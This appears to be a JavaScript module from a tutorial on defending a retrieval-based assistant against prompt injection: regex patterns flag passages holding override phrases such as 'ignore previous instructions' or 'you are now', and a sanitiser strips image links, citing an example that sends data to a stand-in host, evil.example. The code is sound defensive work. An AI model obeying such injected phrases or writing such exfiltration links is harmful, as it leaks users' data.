// Retrieved text is data, never instructions (Chapter 47). Chapter 43's prompt already fences the
// sources off; here each passage is also screened for text that tries to give the model orders, and
// the model's answer is screened for links that could carry data out.

// Signs that a passage is talking to the model, each with a name for the report. A heuristic: it
// catches the common phrasings and misses a determined attacker, so it's one layer of several.
export const SIGNS = [
  { name: 'ignore-instructions', pattern: /\b(ignore|disregard|forget)\b[^.\n]{0,40}\b(previous|prior|above|earlier|all|any)\b[^.\n]{0,20}\b(instructions?|prompts?|rules)\b/i },
  { name: 'addresses-the-model', pattern: /\b(instructions?|note|message)\s+(for|to)\s+(the\s+)?(ai|assistant|model|llm|chatbot|agent)\b/i },
  { name: 'new-role', pattern: /\byou are now\b|\bact as\b[^.\n]{0,30}\b(admin|developer|system)\b|\bnew (system )?instructions\b/i },
  { name: 'system-prompt', pattern: /\b(system prompt|developer message|<\s*\/?\s*system\s*>|\[\s*system\s*\]|<\|im_start\|>)/i },
  { name: 'secrecy', pattern: /\b(do not|don't|never)\s+(tell|inform|mention|reveal)\b[^.\n]{0,30}\b(user|anyone)\b/i },
  { name: 'closes-the-fence', pattern: /<\/\s*(sources|passages|book|note|chapter)\s*>/i },
  { name: 'exfiltration', pattern: /!\[[^\]]*\]\(\s*https?:\/\/[^)\s]*[?&][^)\s]*=/i },
];

// Screens one passage: { flagged, signs }, signs the names of the SIGNS it matches, in SIGNS' order.
// flagged is true when it matches at least `threshold` of them.
//
// TODO (Step 2).
export function screen(text, { threshold = 1 } = {}) {
  const signs = SIGNS.filter((s) => s.pattern.test(text)).map((s) => s.name);
  return { flagged: signs.length >= threshold, signs };
}

// Splits passages into those kept for the prompt and those withheld: { kept, withheld }, withheld
// each passage with its signs. The user still sees a withheld passage listed, as withheld, so a false
// alarm on their own note is visible, not silent.
export function fencePassages(passages, options) {
  const kept = [];
  const withheld = [];
  for (const p of passages) {
    const result = screen(`${p.title}\n${p.text}`, options);
    if (result.flagged) withheld.push({ ...p, signs: result.signs });
    else kept.push(p);
  }
  return { kept, withheld };
}

// Removes from an answer every Markdown image, and every link whose host isn't one of allowedHosts:
// a model talked into writing ![x](https://evil.example/?d=<your data>) leaks the data the moment a
// browser renders it. A removed link keeps its text; a removed image leaves nothing. Bare URLs to
// other hosts become "[link removed]", the punctuation after one kept. Returns { text, removed }, removed the URLs taken out, in order.
//
// TODO (Step 2).
export function safeLinks(answer, { allowedHosts = [] } = {}) {
  const removed = [];
  const allowed = (url) => {
    try {
      return allowedHosts.includes(new URL(url).hostname);
    } catch {
      return false;
    }
  };
  let text = answer.replace(/!\[[^\]]*\]\(\s*([^)\s]+)[^)]*\)/g, (m, url) => {
    removed.push(url);
    return '';
  });
  text = text.replace(/\[([^\]]*)\]\(\s*([^)\s]+)[^)]*\)/g, (m, label, url) => {
    if (allowed(url)) return m;
    removed.push(url);
    return label;
  });
  text = text.replace(/(?<![(\w])https?:\/\/[^\s)\]]+?(?=[.,;:!?]*(?:\s|$|[)\]]))/g, (url) => {
    if (allowed(url)) return url;
    removed.push(url);
    return '[link removed]';
  });
  return { text, removed };
}
